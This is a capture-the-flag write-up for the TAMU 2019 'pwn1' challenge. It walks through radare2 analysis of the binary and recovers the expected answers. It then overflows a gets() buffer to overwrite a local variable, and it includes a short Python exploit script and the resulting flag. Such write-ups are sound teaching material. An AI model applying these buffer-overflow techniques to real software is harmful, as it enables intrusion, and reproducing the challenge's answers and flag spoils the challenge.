# Challenge Name

 * **Event:**
 * **Category:**
 * **Points / Solves:**
 * **Techniques:**

## Overview : What the binary does and output of `file` and `checksec`

1. `file ./pwn1`
Output:
```console
◎ file pwn1
pwn1: ELF 32-bit LSB pie executable, Intel i386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, for GNU/Linux 3.2.0, BuildID[sha1]=d126d8e3812dd7aa1accb16feac888c99841f504, not stripped
```

The file is an executable with lsb endianess (Least Significant Byte, meaning little endian), meant for 32-bit systems. Not stripped, so symbol table ok.

```text
    Arch:       i386-32-little
    RELRO:      Full RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        PIE enabled
    Stripped:   No
```
* **Environment:** Arch Linux (WSL2) x86_64 GNU/Linux

No canary found. Cool. A buffer overflow might be possible

Executing the executable: `./pwn1`
Output:
```console
Stop! Who would cross the Bridge of Death must answer me these questions three, ere the other side he see.
What... is your name?
0bsrc
I don't know that! Auuuuuuuugh!
```
## Reverse Engineering, Vulnerability : Core functionality and exact bug

`r2 -d -A ./pwn1`

Throughout the main function i saw many fgets and gets functions being called. That was expected as the program ask different questions, but it asks them one at a time, only if each is correct. So i suppose we must find, for each question the required value we should pass.


## Exploitation Strategy

1. **Let's find the first value**

The first value is obtained from the user through input with fgets. This is the important section :
```nasm
│           0x5663f7f1      e83afdffff     call sym.imp.fgets          ; char *fgets(char *s, int size, FILE *stream)
│           0x5663f7f6      83c410         add esp, 0x10
│           0x5663f7f9      83ec08         sub esp, 8
│           0x5663f7fc      8d8361eaffff   lea eax, [ebx - 0x159f]
│           0x5663f802      50             push eax
│           0x5663f803      8d45c5         lea eax, [var_3bh]
│           0x5663f806      50             push eax
│           0x5663f807      e804fdffff     call sym.imp.strcmp         ; int strcmp(const char *s1, const char *s2)
```

Firstly, I will set a breakpoint at the instruction at address `0x5663f803` with the instruction `db 0x5663f803` and then will continue : `dc`
I typed the input (my own name cuz why not) and then executed `dr eax` to see to which address `eax` points. It says : `0x5663fa11`\
Let's analyse that portion of memory with: `px 64 @ 0x5663fa11`
Output:
```nasm
- offset -  1112 1314 1516 1718 191A 1B1C 1D1E 1F20  123456789ABCDEF0
0x5663fa11  5369 7220 4c61 6e63 656c 6f74 206f 6620  Sir Lancelot of
0x5663fa21  4361 6d65 6c6f 740a 0000 0049 2064 6f6e  Camelot....I don
0x5663fa31  2774 206b 6e6f 7720 7468 6174 2120 4175  't know that! Au
0x5663fa41  7575 7575 7575 7567 6821 0057 6861 742e  uuuuuuugh!.What.
```

I feel the urge right now to just assume `Sir Lancelot of Camelot` is the expected input.

But i think it's a good habit to inspect everything.
We know that the `const char* s2` variable whose address is stored inside eax at instruction `0x5663f7fc`, is passed as one of the arguments to strcmp() function and that it's then compared with our input. For this reason i suppose it must necessarily have the same size as our input, right?
In order to see how many characters to extract starting from the byte at address `0x5663fa11` we can just see the integer value that was passed to the function fgets() when our input was taken. Indeed, fgets is declared as:
```console
char *fgets(int size;
            char s[restrict size], int size, FILE *restrict stream);
```
That means the second value passed is the size variable.
Let's analyze again the disassembly content:
```nasm
0x5663f7ea      50             push eax
│           0x5663f7eb      6a2b           push 0x2b                   ; '+' ; 43
│           0x5663f7ed      8d45c5         lea eax, [var_3bh]
│           0x5663f7f0      50             push eax
│           0x5663f7f1      e83afdffff     call sym.imp.fgets          ; char *fgets(char *s, int size, FILE *stream)
```
The expected size is `0x2b`, meaning 43, but `Sir Lancelot of Camelot` has only 23 characters. Huh?
Remember that fgets reads the characters and stop only if it come across a '\n' character, EOF (End Of File), or read size-1 characters. After that it puts a '\0' character and stop. 

This is the reason why even if the expected size is 43, it can still read only 23 characters. Another thing to notice in the hex dump is that after `Sir Lancelot of Camelot` we can see the characters `0x0a` ('\n', sent when we press ENTER), and after that three terminator characters, `0x00` ('\0')

First answer: `Sir Lancelot of Camelot`

2. **I used the same process for obtaining the second answer.**

Second answer : `To seek the Holy Grail.`

Doing this wasn't hard, but was quite annoying cuz i had to necessarily enter a wrong answer first, cuz i had to set a breakpoint after the fgets() function calling in order to analyse to which value it was compared. Then i had to run the program again but typing the correct values for each input in order to make sure the program continue with the next questions.
I had to use `ood` (reopen in debug mode) everytime btw.

3. **It seems that the last input function is the boss.**

This is quite fortunate considering gets() literally fucks off security, by not specifying the expected size for the buffer, so a buffer overflow here is ez.

This is the important part:
```nasm
│           0x565b28aa      e871fcffff     call sym.imp.gets           ; char *gets(char *s)
│           0x565b28af      83c410         add esp, 0x10
│           0x565b28b2      817df0c810..   cmp dword [var_10h], 0xdea110c8
│       ┌─< 0x565b28b9      7507           jne 0x565b28c2
│       │   0x565b28bb      e83dfeffff     call sym.print_flag
│      ┌──< 0x565b28c0      eb12           jmp 0x565b28d4
│      │└─> 0x565b28c2      83ec0c         sub esp, 0xc
│      │    0x565b28c5      8d837ceaffff   lea eax, [ebx - 0x1584]
│      │    0x565b28cb      50             push eax
│      │    0x565b28cc      e87ffcffff     call sym.imp.puts           ; int puts(const char *s)
```
As you can see the `cmp` instruction compares 4Bytes from `dword [var_10h]` with `0xdea110c8`.

`var_10h` is just a placeholder that radare2 itself creates. This placeholder just indicates the address `ebp - 0x10`, meaning `ebp - 16`. This means that we have to cause a buffer overflow that ensures us to replace the 4 Bytes at position `ebp - 16`, `ebp - 15`, `ebp - 14` and `ebp - 13` with `0xdea110c8`. But we have to pass this value considering two things:
- First of all this binary is meant for a system with endianess set to little endian. So we must pass the values from 0xc0, all the way up to 0xde.
- We cannot just pass them as they are through the input, but we should use the tool p32() from pwntools, that allow us to convert those bytes into a python bytes object and then send the payload to the program.

4. **Let's see how many characters are needed for overflowing**
The important section of the hex dump is this one:
```nasm
│           0x565b28a6      8d45c5         lea eax, [var_3bh]
│           0x565b28a9      50             push eax
│           0x565b28aa      e871fcffff     call sym.imp.gets           ; char *gets(char *s)
│           0x565b28af      83c410         add esp, 0x10
│           0x565b28b2      817df0c810..   cmp dword [var_10h], 0xdea110c8
│       ┌─< 0x565b28b9      7507           jne 0x565b28c2
│       │   0x565b28bb      e83dfeffff     call sym.print_flag
│      ┌──< 0x565b28c0      eb12           jmp 0x565b28d4
```

The pointer `char *s` is the one that points to the first character of our input after the `gets()` function request it, and that pointer, as we can see in the disassembled content, is mapped as `var_3bh`, which correspond to `ebp - 0x3b`, meaning `ebp-59`. On the other hand the 4 Bytes we need to overflow is at `ebp - 0x10`, meaning `ebp - 16`. Our payload can have 59-16=43 random bytes, but after those we need to give as input 4 Bytes of data that correspond to `0xdea110c8`, from 0xc8 all the way up to 0xde (little endian). 

## Exploit script

```python
from mypwn import *
# I'm using `mypwn`, created by me. You should use pwntools.

p = Process("./pwn1")

for answer in ["Sir Lancelot of Camelot\n", "To seek the Holy Grail.\n"]:
    p.send(bytearray(answer, "utf-8"))

payload = b'A'*43 + p32(0xdea110c8) + b'\n' # DO NOT FORGET '\n'
p.send(payload)

p.recvall()

p.close()
```

Doing this was quite cool considering i used only `mypwn` features. 

## Flag

Well, actually the program just opens a `flag.txt` file on the machine all this exploitation is done. Obviously the original flag.txt file lives on the server from where this challenge was meant to be solved.
For this reason i just created a `flag.txt` file locally and put : `gigem{34sy_CC428ECD75A0D392}`, that is the flag that players in TAMU 2019 pwn1 ctf would get by solving this challenge.

After executing: `python execute.py` i got:
```console
◎ python execute.py
Stop! Who would cross the Bridge of Death must answer me these questions three, ere the other side he see.
What... is your name?
What... is your quest?
What... is my secret?
Right. Off you go.
gigem{34sy_CC428ECD75A0D392}

```

